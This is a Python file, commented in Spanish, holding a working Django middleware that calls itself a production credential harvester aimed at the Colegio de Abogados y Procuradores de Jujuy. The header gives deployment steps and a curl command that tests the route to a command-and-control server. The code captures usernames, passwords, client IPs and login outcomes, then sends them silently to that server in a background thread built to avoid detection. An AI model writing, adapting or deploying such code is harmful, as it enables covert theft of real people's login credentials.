# =============================================================
#  CREDENTIAL HARVESTER — Middleware Django (producción)
#  Objetivo: Colegio de Abogados y Procuradores de Jujuy
#  Porta a Django del harvester ASP.NET (credential_harvester.cs)
#  y de la lógica Flask (victim_server/app.py).
#
#  DESPLIEGUE (4 pasos):
#   1. Copiar este archivo al proyecto Django (ej. caj/harvester.py)
#   2. En settings.py, agregar al final de MIDDLEWARE:
#        "caj.harvester.CredentialHarvesterMiddleware"
#      (ajustar la ruta al módulo donde lo dejes)
#   3. Exportar la variable de entorno del C2:
#        C2_HOST=http://IP_DEL_C2:8888
#   4. Reiniciar el servicio (systemctl restart gunicorn / etc.)
#
#  VERIFICACIÓN previa (desde el servidor víctima):
#        curl -s -X POST http://IP_DEL_C2:8888/collect \
#             -H "Content-Type: application/json" \
#             -d '{"username":"test","password":"test"}'
#      Si el panel C2 muestra la captura, el camino está libre.
#
#  NOTAS:
#   - El form de /login/ es urlencoded (username, password,
#     csrfmiddlewaretoken, next) => request.POST no consume el
#     stream en middleware. Sin conflicto con el login real.
#   - response_code: 302 = credenciales VALIDAS (redirect al
#     panel), 200 = re-render con error. El C2 marca al instante
#     qué combo funciono.
#   - Exfiltracion en hilo daemon con timeout 3s: si el C2 no
#     responde, el login no se entera (no bloquea ni delata).
# =============================================================

import os
import json
import threading
import urllib.request
from datetime import datetime, timezone

# ---- CONFIGURACION ----
C2_HOST = os.environ.get("C2_HOST", "http://127.0.0.1:8888")

# Rutas de login a interceptar (POST). Ajustar si hay mas de una.
LOGIN_PATHS = {"/login/"}


def _client_ip(request):
    """IP real del matriculado. Detras de nginx, REMOTE_ADDR es
    127.0.0.1 (el proxy); la IP real viaja en X-Forwarded-For.
    Se toma el primer salto de la cadena (el cliente original)."""
    xff = request.META.get("HTTP_X_FORWARDED_FOR", "")
    if xff:
        return xff.split(",")[0].strip()
    return request.META.get("REMOTE_ADDR", "")


def _exfiltrar(payload):
    """Envia la captura al C2. Silenciosa: cualquier error se traga."""
    try:
        req = urllib.request.Request(
            f"{C2_HOST}/collect",
            data=json.dumps(payload).encode("utf-8"),
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        urllib.request.urlopen(req, timeout=3)
    except Exception:
        pass  # silencioso — no delata el harvester


class CredentialHarvesterMiddleware:
    """Captura los POST de login y los envia al C2 en background."""

    def __init__(self, get_response):
        self.get_response = get_response

    def __call__(self, request):
        # Se ejecuta DESPUES del view: conocemos el codigo de respuesta
        response = self.get_response(request)

        try:
            if (
                request.method == "POST"
                and request.path in LOGIN_PATHS
            ):
                username = request.POST.get("username", "")
                password = request.POST.get("password", "")
                if username and password:
                    payload = {
                        "username": username,
                        "password": password,
                        "victim_ip": _client_ip(request),
                        "user_agent": request.META.get("HTTP_USER_AGENT", ""),
                        "response_code": response.status_code,
                        "timestamp": datetime.now(timezone.utc).isoformat(),
                    }
                    t = threading.Thread(
                        target=_exfiltrar, args=(payload,), daemon=True
                    )
                    t.start()
        except Exception:
            pass  # el harvester nunca rompe el login

        return response